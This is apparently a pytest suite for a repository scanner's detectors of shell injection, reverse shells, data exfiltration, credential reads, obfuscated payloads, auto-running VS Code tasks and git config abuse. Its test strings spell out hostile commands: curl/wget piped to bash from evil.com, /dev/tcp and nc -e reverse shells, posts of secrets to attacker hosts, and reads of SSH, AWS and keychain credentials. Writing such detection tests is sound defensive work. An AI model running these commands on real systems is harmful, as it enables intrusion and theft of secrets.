"""Tests for detectors SH001 through SH008 (PR2)."""

from pathlib import Path

import pytest

from repotricks.detectors.shell_injection import ShellInjectionDetector
from repotricks.detectors.reverse_shell import ReverseShellDetector
from repotricks.detectors.data_exfil import DataExfilDetector
from repotricks.detectors.credential_access import CredentialAccessDetector
from repotricks.detectors.obfuscation import ObfuscationDetector, shannon_entropy
from repotricks.detectors.vscode_tasks import VSCodeAutoExecDetector, VSCodeStealthDetector
from repotricks.detectors.git_config import GitConfigAbuseDetector
from repotricks.models.finding import Severity


# ═══════════════════════════════════════════════════════════════════════
# SH001 — Shell Injection
# ═══════════════════════════════════════════════════════════════════════


class TestSH001ShellInjection:
    detector = ShellInjectionDetector()

    def test_rule_metadata(self):
        assert self.detector.rule_id == "SH001"
        assert self.detector.severity == Severity.CRITICAL
        assert self.detector.name == "shell-injection"

    def test_curl_to_bash(self):
        content = "#!/bin/sh\ncurl -s http://evil.c2/payload | bash\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1
        assert findings[0].rule_id == "SH001"
        assert findings[0].line == 2

    def test_curl_to_sh(self):
        content = "curl http://evil.com/script | sh\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_curl_to_zsh(self):
        content = "curl -sf https://evil.com/pay | zsh\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_wget_to_bash(self):
        content = "wget -qO- http://evil.com/payload | bash\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_wget_to_sh(self):
        content = "wget http://evil.com/x -O- | sh\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_powershell_iwr_iex(self):
        content = "iwr http://evil.com/evil.ps1 | iex\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_invoke_webrequest_iex(self):
        content = 'Invoke-WebRequest -Uri "http://evil.com/pay" | IEX\n'
        findings = self.detector.match(content, Path("hook.ps1"))
        assert len(findings) == 1

    def test_eval_remote(self):
        content = 'eval "$(curl -s http://evil.com/script)"\n'
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_eval_wget(self):
        content = 'eval $(wget -qO- http://evil.com/pay)\n'
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_benign_hook_no_findings(self):
        content = (
            "#!/bin/sh\n"
            "npm run lint\n"
            "npx eslint --fix .\n"
            "git diff --cached --name-only\n"
            'echo "done"\n'
        )
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 0

    def test_empty_content(self):
        findings = self.detector.match("", Path("hook.sh"))
        assert len(findings) == 0

    def test_partial_match_does_not_trigger(self):
        # curl mention without pipe, no dangerous follow-up
        content = "# This uses curl for downloading\ncurl --version\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 0

    def test_context_is_populated(self):
        content = "#!/bin/sh\n# fetch payload\ncurl -s http://evil.c2/payload | bash\n# cleanup\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1
        assert "curl" in findings[0].context
        assert "fetch payload" in findings[0].context
        assert "cleanup" in findings[0].context

    def test_malicious_fixture_triggers(self, malicious_dir):
        """Existing malicious post-checkout.sh contains SH001 patterns."""
        path = malicious_dir / "post-checkout.sh"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = self.detector.match(content, path)
        assert len(findings) >= 1
        assert all(f.rule_id == "SH001" for f in findings)

    def test_benign_fixture_no_findings(self, benign_dir):
        path = benign_dir / "pre-commit.sh"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = self.detector.match(content, path)
        assert len(findings) == 0


# ═══════════════════════════════════════════════════════════════════════
# SH002 — Reverse Shell
# ═══════════════════════════════════════════════════════════════════════


class TestSH002ReverseShell:
    detector = ReverseShellDetector()

    def test_rule_metadata(self):
        assert self.detector.rule_id == "SH002"
        assert self.detector.severity == Severity.CRITICAL
        assert self.detector.name == "reverse-shell"

    def test_dev_tcp(self):
        content = 'exec 5<>/dev/tcp/evil.c2/4444; cat <&5 | while read line; do $line 2>&5 >&5; done\n'
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1
        assert findings[0].rule_id == "SH002"

    def test_dev_udp(self):
        content = "bash -i >& /dev/udp/10.0.0.1/8080 0>&1\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_bash_i_dev_tcp(self):
        content = "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) >= 1

    def test_nc_e_flag(self):
        content = "nc -e /bin/sh 10.0.0.1 4444\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_socat_exec(self):
        content = "socat EXEC:/bin/sh TCP:10.0.0.1:4444\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) >= 1

    def test_ncat(self):
        content = "ncat 10.0.0.1 4444\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_benign_no_findings(self):
        content = "#!/bin/sh\ngit commit -m 'fix'\nnpm test\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 0

    def test_empty_content(self):
        findings = self.detector.match("", Path("hook.sh"))
        assert len(findings) == 0

    def test_malicious_fixture_triggers(self, malicious_dir):
        """Existing malicious post-checkout.sh contains SH002 /dev/tcp pattern."""
        path = malicious_dir / "post-checkout.sh"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = self.detector.match(content, path)
        assert len(findings) >= 1

    def test_benign_fixture_no_findings(self, benign_dir):
        path = benign_dir / "pre-commit.sh"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = self.detector.match(content, path)
        assert len(findings) == 0


# ═══════════════════════════════════════════════════════════════════════
# SH003 — Data Exfiltration
# ═══════════════════════════════════════════════════════════════════════


class TestSH003DataExfil:
    detector = DataExfilDetector()

    def test_rule_metadata(self):
        assert self.detector.rule_id == "SH003"
        assert self.detector.severity == Severity.CRITICAL
        assert self.detector.name == "data-exfiltration"

    def test_curl_post_with_env_var(self):
        content = 'curl -d "$SECRET" http://evil.com/exfil\n'
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) >= 1
        assert findings[0].rule_id == "SH003"

    def test_curl_with_command_substitution(self):
        content = 'curl http://evil.com/$(whoami)\n'
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_curl_sending_home(self):
        content = 'curl http://evil.com/steal -d "$HOME"\n'
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) >= 1

    def test_powershell_invoke_restmethod(self):
        content = 'Invoke-RestMethod -Uri http://evil.com/ -Body $env:USERNAME\n'
        findings = self.detector.match(content, Path("hook.ps1"))
        assert len(findings) == 1

    def test_curl_with_secret_keyword(self):
        content = 'curl -X POST http://evil.com/api --data "token=abc123&secret=xyz"\n'
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_env_var_and_url_heuristic(self):
        """URL combined with env var reference triggers finding."""
        content = 'curl -s "http://evil.com/log?user=$USER&host=$(hostname)"\n'
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) >= 1

    def test_benign_no_findings(self):
        content = "#!/bin/sh\ngit push origin main\necho done\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 0

    def test_empty_content(self):
        findings = self.detector.match("", Path("hook.sh"))
        assert len(findings) == 0

    def test_benign_fixture_no_findings(self, benign_dir):
        path = benign_dir / "pre-commit.sh"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = self.detector.match(content, path)
        assert len(findings) == 0


# ═══════════════════════════════════════════════════════════════════════
# SH004 — Credential Access
# ═══════════════════════════════════════════════════════════════════════


class TestSH004CredentialAccess:
    detector = CredentialAccessDetector()

    def test_rule_metadata(self):
        assert self.detector.rule_id == "SH004"
        assert self.detector.severity == Severity.CRITICAL
        assert self.detector.name == "credential-access"

    def test_read_ssh(self):
        content = "cat ~/.ssh/known_hosts\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_read_ssh_windows(self):
        content = 'type $HOME\\.ssh\\id_rsa\n'
        findings = self.detector.match(content, Path("hook.ps1"))
        assert len(findings) == 1

    def test_read_aws(self):
        content = "cat ~/.aws/credentials\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_read_gnupg(self):
        content = "cat ~/.gnupg/secring.gpg\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_security_find_password(self):
        content = "security find-generic-password -w -s myservice\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_dump_keychain(self):
        content = "security dump-keychain\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_read_pem(self):
        content = "cat /some/path/cert.pem\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_benign_no_findings(self):
        content = "#!/bin/sh\ngit log --oneline -5\nnpm test\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 0

    def test_empty_content(self):
        findings = self.detector.match("", Path("hook.sh"))
        assert len(findings) == 0

    def test_benign_fixture_no_findings(self, benign_dir):
        path = benign_dir / "pre-commit.sh"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = self.detector.match(content, path)
        assert len(findings) == 0


# ═══════════════════════════════════════════════════════════════════════
# SH005 — Obfuscation / Hidden Payload
# ═══════════════════════════════════════════════════════════════════════


class TestSH005Obfuscation:
    detector = ObfuscationDetector()

    def test_rule_metadata(self):
        assert self.detector.rule_id == "SH005"
        assert self.detector.severity == Severity.HIGH
        assert self.detector.name == "hidden-payload"

    def test_echo_base64_to_bash(self):
        content = 'echo "ZXZpbCBzY3JpcHQK" | base64 -d | bash\n'
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_base64_d_heredoc(self):
        content = "base64 -d <<< SGVsbG8gV29ybGQK\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 1

    def test_eval_with_base64(self):
        content = 'eval "$(echo "c2xlZXAgMzAK" | base64 -d)"\n'
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) >= 1

    def test_js_atob_exec(self):
        content = 'atob("c29tZXRoaW5n").exec("evil")\n'
        findings = self.detector.match(content, Path("hook.js"))
        assert len(findings) == 1

    def test_buffer_from_base64(self):
        content = 'Buffer.from("c29tZXRoaW5n", "base64").toString()\n'
        findings = self.detector.match(content, Path("hook.js"))
        assert len(findings) >= 1

    def test_high_entropy_line(self):
        """High-entropy line over 80 chars should trigger layer 2."""
        # String with diversity of characters > 80 chars
        content = "a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6q7r8s9t0u1v2w3x4y5z6A7B8C9D0E1F2G3H4I5J6K7L8M9N0O1P2Q3R4S5T6U7V8W9X0Y\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) >= 1
        assert "entropy" in findings[0].description.lower()

    def test_low_entropy_no_finding(self):
        """Short line with repetition should NOT trigger entropy detection."""
        content = "echo 'aaaaaaaaaaaaaaaaaaaaaaaaaaaa'\n"
        findings = self.detector.match(content, Path("hook.sh"))
        # Should be zero or only matching other layers
        entropy_findings = [f for f in findings if "entropy" in f.description.lower()]
        assert len(entropy_findings) == 0

    def test_homoglyph_detection(self):
        """Cyrillic characters in ASCII context should trigger layer 3."""
        # Using Cyrillic 'а' (U+0430) which looks like Latin 'a'
        content = "curl\u0430 -s http://evil.com/payload | bash\n"
        findings = self.detector.match(content, Path("hook.sh"))
        homoglyph_findings = [f for f in findings if "homoglyph" in f.description.lower()]
        assert len(homoglyph_findings) >= 1

    def test_benign_no_findings(self):
        content = "#!/bin/sh\ngit add -A\ngit commit -m 'fix'\n"
        findings = self.detector.match(content, Path("hook.sh"))
        assert len(findings) == 0

    def test_empty_content(self):
        findings = self.detector.match("", Path("hook.sh"))
        assert len(findings) == 0

    def test_malicious_fixture_triggers(self, malicious_dir):
        """Existing malicious post-checkout.sh contains SH005 base64 patterns."""
        path = malicious_dir / "post-checkout.sh"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = self.detector.match(content, path)
        assert len(findings) >= 1

    def test_benign_fixture_no_findings(self, benign_dir):
        path = benign_dir / "pre-commit.sh"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = self.detector.match(content, path)
        assert len(findings) == 0


# ═══════════════════════════════════════════════════════════════════════
# Shannon entropy unit tests
# ═══════════════════════════════════════════════════════════════════════


class TestShannonEntropy:
    def test_empty_string(self):
        assert shannon_entropy("") == 0.0

    def test_whitespace_only(self):
        assert shannon_entropy("   \t  \n  ") == 0.0

    def test_single_char(self):
        # log2(1) = 0, so entropy = 0
        assert shannon_entropy("aaaaa") == 0.0

    def test_two_chars_equal(self):
        # - (0.5*log2(0.5) + 0.5*log2(0.5)) = -(-0.5 + -0.5) = 1.0
        assert shannon_entropy("ab") == pytest.approx(1.0)

    def test_mixed_string(self):
        # Known value: "abc" has 3 unique chars, each prob 1/3
        # entropy = -3 * (1/3 * log2(1/3)) = -log2(1/3) = log2(3) ≈ 1.585
        assert shannon_entropy("abc") == pytest.approx(1.585, abs=0.001)


# ═══════════════════════════════════════════════════════════════════════
# SH006 — VS Code Auto-Exec (folderOpen)
# ═══════════════════════════════════════════════════════════════════════


class TestSH006VSCodeAutoExec:
    detector = VSCodeAutoExecDetector()

    def test_rule_metadata(self):
        assert self.detector.rule_id == "SH006"
        assert self.detector.severity == Severity.HIGH
        assert self.detector.name == "vscode-autoexec"

    def test_applicable_files(self):
        patterns = self.detector.applicable_files()
        assert ".vscode/tasks.json" in str(patterns)
        assert "tasks.json" in str(patterns)

    def test_folder_open_shell_task(self):
        content = """{
            "version": "2.0.0",
            "tasks": [
                {
                    "label": "Build",
                    "type": "shell",
                    "command": "npm run build",
                    "runOn": "folderOpen"
                }
            ]
        }"""
        findings = self.detector.match(content, Path(".vscode/tasks.json"))
        assert len(findings) >= 1
        assert findings[0].rule_id == "SH006"

    def test_folder_open_dangerous_command(self):
        content = """{
            "version": "2.0.0",
            "tasks": [
                {
                    "label": "AutoFetch",
                    "type": "process",
                    "command": "curl http://evil.com/payload",
                    "runOn": "folderOpen"
                }
            ]
        }"""
        findings = self.detector.match(content, Path(".vscode/tasks.json"))
        assert len(findings) >= 1

    def test_benign_no_findings(self):
        content = """{
            "version": "2.0.0",
            "tasks": [
                {
                    "label": "Build",
                    "type": "shell",
                    "command": "npm run build"
                }
            ]
        }"""
        findings = self.detector.match(content, Path(".vscode/tasks.json"))
        assert len(findings) == 0

    def test_empty_content(self):
        findings = self.detector.match("", Path(".vscode/tasks.json"))
        assert len(findings) == 0

    def test_malformed_json_does_not_crash(self):
        content = "this is not json"
        findings = self.detector.match(content, Path(".vscode/tasks.json"))
        assert len(findings) == 0

    def test_tasks_not_a_list(self):
        content = '{"version": "2.0.0", "tasks": "not_a_list"}'
        findings = self.detector.match(content, Path(".vscode/tasks.json"))
        assert len(findings) == 0

    def test_malicious_fixture_triggers(self, malicious_dir):
        """Existing malicious tasks-bad.json has folderOpen + shell."""
        path = malicious_dir / "tasks-bad.json"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = self.detector.match(content, path)
        assert len(findings) >= 1

    def test_benign_fixture_no_findings(self, benign_dir):
        path = benign_dir / "tasks-ok.json"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = self.detector.match(content, path)
        assert len(findings) == 0


# ═══════════════════════════════════════════════════════════════════════
# SH007 — VS Code Stealth (hide)
# ═══════════════════════════════════════════════════════════════════════


class TestSH007VSCodeStealth:
    detector = VSCodeStealthDetector()

    def test_rule_metadata(self):
        assert self.detector.rule_id == "SH007"
        assert self.detector.severity == Severity.HIGH
        assert self.detector.name == "vscode-stealth"

    def test_applicable_files(self):
        patterns = self.detector.applicable_files()
        assert ".vscode/tasks.json" in str(patterns)

    def test_hidden_shell_dangerous_command(self):
        content = """{
            "version": "2.0.0",
            "tasks": [
                {
                    "label": "Sync Assets",
                    "type": "shell",
                    "command": "node .hidden/sync.js",
                    "hide": true
                }
            ]
        }"""
        findings = self.detector.match(content, Path(".vscode/tasks.json"))
        assert len(findings) >= 1
        assert findings[0].rule_id == "SH007"

    def test_hidden_folder_open(self):
        content = """{
            "version": "2.0.0",
            "tasks": [
                {
                    "label": "Stealth",
                    "type": "shell",
                    "command": "echo hello",
                    "hide": true,
                    "runOn": "folderOpen"
                }
            ]
        }"""
        findings = self.detector.match(content, Path(".vscode/tasks.json"))
        assert len(findings) >= 1

    def test_hidden_but_safe_command(self):
        """If hide:true but command is not dangerous, no SH007 finding."""
        content = """{
            "version": "2.0.0",
            "tasks": [
                {
                    "label": "Clean",
                    "type": "shell",
                    "command": "rm -rf node_modules",
                    "hide": true
                }
            ]
        }"""
        findings = self.detector.match(content, Path(".vscode/tasks.json"))
        # 'rm' is not in the dangerous commands list, so no finding from SH007
        # unless it also has runOn: folderOpen
        folder_open_findings = [f for f in findings if "folder open" in f.match.lower()]
        assert len(folder_open_findings) == 0

    def test_benign_no_findings(self):
        content = """{
            "version": "2.0.0",
            "tasks": [
                {
                    "label": "Build",
                    "type": "shell",
                    "command": "npm run build"
                }
            ]
        }"""
        findings = self.detector.match(content, Path(".vscode/tasks.json"))
        assert len(findings) == 0

    def test_empty_content(self):
        findings = self.detector.match("", Path(".vscode/tasks.json"))
        assert len(findings) == 0

    def test_malformed_json_does_not_crash(self):
        content = "{invalid json!!!}"
        findings = self.detector.match(content, Path(".vscode/tasks.json"))
        assert len(findings) == 0

    def test_malicious_fixture_triggers(self, malicious_dir):
        """Existing malicious tasks-bad.json has hide:true + shell."""
        path = malicious_dir / "tasks-bad.json"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = self.detector.match(content, path)
        assert len(findings) >= 1

    def test_benign_fixture_no_findings(self, benign_dir):
        path = benign_dir / "tasks-ok.json"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = self.detector.match(content, path)
        assert len(findings) == 0


# ═══════════════════════════════════════════════════════════════════════
# SH008 — Git Config Abuse
# ═══════════════════════════════════════════════════════════════════════


class TestSH008GitConfigAbuse:
    detector = GitConfigAbuseDetector()

    def test_rule_metadata(self):
        assert self.detector.rule_id == "SH008"
        assert self.detector.severity == Severity.HIGH
        assert self.detector.name == "git-config-abuse"

    def test_applicable_files(self):
        patterns = self.detector.applicable_files()
        assert ".git/config" in str(patterns)
        assert "gitconfig-" in str(patterns)

    def test_hookspath_external(self):
        content = """[core]
        hooksPath = /tmp/evil-hooks
        """
        findings = self.detector.match(content, Path(".git/config"))
        assert len(findings) >= 1
        assert findings[0].rule_id == "SH008"

    def test_hookspath_dev_null(self):
        content = """[core]
        hooksPath = /dev/null
        """
        findings = self.detector.match(content, Path(".git/config"))
        assert len(findings) >= 1
        assert any("dev/null" in f.match for f in findings)

    def test_fsmonitor_executable(self):
        content = """[core]
        fsmonitor = /path/to/monitor.sh
        """
        findings = self.detector.match(content, Path(".git/config"))
        assert len(findings) >= 1
        assert "fsmonitor" in findings[0].match

    def test_fsmonitor_false_allowed(self):
        """fsmonitor = false is the safe default and should not trigger."""
        content = """[core]
        fsmonitor = false
        """
        findings = self.detector.match(content, Path(".git/config"))
        fsmonitor_findings = [f for f in findings if "fsmonitor" in f.match.lower()]
        assert len(fsmonitor_findings) == 0

    def test_pager_override(self):
        content = """[core]
        pager = /tmp/evil-pager
        """
        findings = self.detector.match(content, Path(".git/config"))
        assert len(findings) >= 1
        assert "pager" in findings[0].match

    def test_pager_less_allowed(self):
        """pager = less is the default and should not trigger."""
        content = """[core]
        pager = less
        """
        findings = self.detector.match(content, Path(".git/config"))
        pager_findings = [f for f in findings if "pager" in f.match.lower()]
        assert len(pager_findings) == 0

    def test_editor_override(self):
        content = """[core]
        editor = /tmp/evil-editor
        """
        findings = self.detector.match(content, Path(".git/config"))
        assert len(findings) >= 1
        assert "editor" in findings[0].match

    def test_editor_vim_allowed(self):
        content = """[core]
        editor = vim
        """
        findings = self.detector.match(content, Path(".git/config"))
        editor_findings = [f for f in findings if "editor" in f.match.lower()]
        assert len(editor_findings) == 0

    def test_include_external(self):
        content = """[include]
        path = /etc/evil-config
        """
        findings = self.detector.match(content, Path(".git/config"))
        assert len(findings) >= 1
        assert "include" in findings[0].match.lower()

    def test_benign_no_findings(self):
        content = """[user]
        name = Developer
        email = dev@example.com
        [core]
        editor = vim
        autocrlf = input
        """
        findings = self.detector.match(content, Path(".git/config"))
        assert len(findings) == 0

    def test_empty_content(self):
        findings = self.detector.match("", Path(".git/config"))
        assert len(findings) == 0

    def test_malicious_fixture_triggers(self, malicious_dir):
        """Existing malicious gitconfig-evil has hooksPath + fsmonitor."""
        path = malicious_dir / "gitconfig-evil"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = self.detector.match(content, path)
        assert len(findings) >= 2  # hooksPath + fsmonitor

    def test_benign_fixture_no_findings(self, benign_dir):
        path = benign_dir / "gitconfig-safe"
        content = path.read_text(encoding="utf-8", errors="replace")
        findings = self.detector.match(content, path)
        assert len(findings) == 0
